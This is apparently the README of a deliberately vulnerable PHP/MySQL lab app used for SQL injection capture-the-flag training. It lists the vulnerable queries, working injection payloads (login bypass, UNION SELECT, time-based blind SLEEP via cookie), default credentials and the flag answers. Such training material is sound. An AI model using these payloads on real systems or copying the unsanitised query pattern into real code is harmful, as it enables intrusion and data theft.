
# SQLi CTF — Intentionally Vulnerable Web App (MySQL + PHP)

> **For local training only. Do NOT expose to the public internet.**

## Quick Start (Docker)

Requirements: Docker + Docker Compose

```bash
cd SQLi-CTF-Web
docker compose up --build
```

- Web: http://localhost:8088
- MySQL exposed on host: `127.0.0.1:3307` (user: `ctfuser`, pass: `ctfpass`, db: `ctf`)

If you want a clean reset:
```bash
docker compose down -v
docker compose up --build
```

## Challenges

1. **Login Bypass** (`/login.php`)
   - Vulnerable query:
     ```sql
     SELECT id, username FROM users WHERE username = '$u' AND password = '$p' LIMIT 1
     ```
   - Try payloads like `' OR 1=1 -- +` to log in as first user.
   - On "success", the app prints the **login** flag.

2. **UNION Search** (`/search.php?q=`)
   - Vulnerable query:
     ```sql
     SELECT id, name, price FROM products WHERE name LIKE '%$q%'
     ```
   - Columns: `(id INT, name VARCHAR, price DECIMAL)`
   - Example approach to leak `flags.flag`:
     ```
     ?q=%' UNION SELECT 1, flag, 0 FROM flags WHERE challenge='search' -- +
     ```

3. **Numeric Param** (`/product.php?id=1`)
   - Vulnerable query:
     ```sql
     SELECT id, name, price FROM products WHERE id = $id
     ```
   - Use boolean-based or UNION-based injections to read from `flags` table:
     ```
     ?id=1 UNION SELECT 1, (SELECT flag FROM flags WHERE challenge='product'), 0 -- +
     ```

4. **Time-Based Blind via Cookie** (`/blind.php`)
   - Reads `uid` cookie directly in SQL:
     ```sql
     SELECT username FROM users WHERE id = <cookie>
     ```
   - Example pattern:
     - Set cookie `uid` to:
       ```
       1 AND IF((SELECT SUBSTRING(flag,1,1) FROM flags WHERE challenge='blind')='f', SLEEP(3), 0)
       ```
     - Observe delay in response or `X-Query-Time` header.

## Database

Seeded tables:
- `users(id, username, password)`
- `products(id, name, price)`
- `notes(id, user_id, note)`
- `flags(id, challenge, flag)`

Flags:
- `login` → `flag{login_bypass_solved}`
- `search` → `flag{union_select_works}`
- `product` → `flag{numeric_injection_achieved}`
- `blind` → `flag{time_based_blind_master}`

## Legal & Safety Notice

This repository is intentionally vulnerable and intended **only** for lawful, educational use in a controlled lab environment. Do not scan, attack, or deploy this application on networks you do not own or have explicit permission to test.
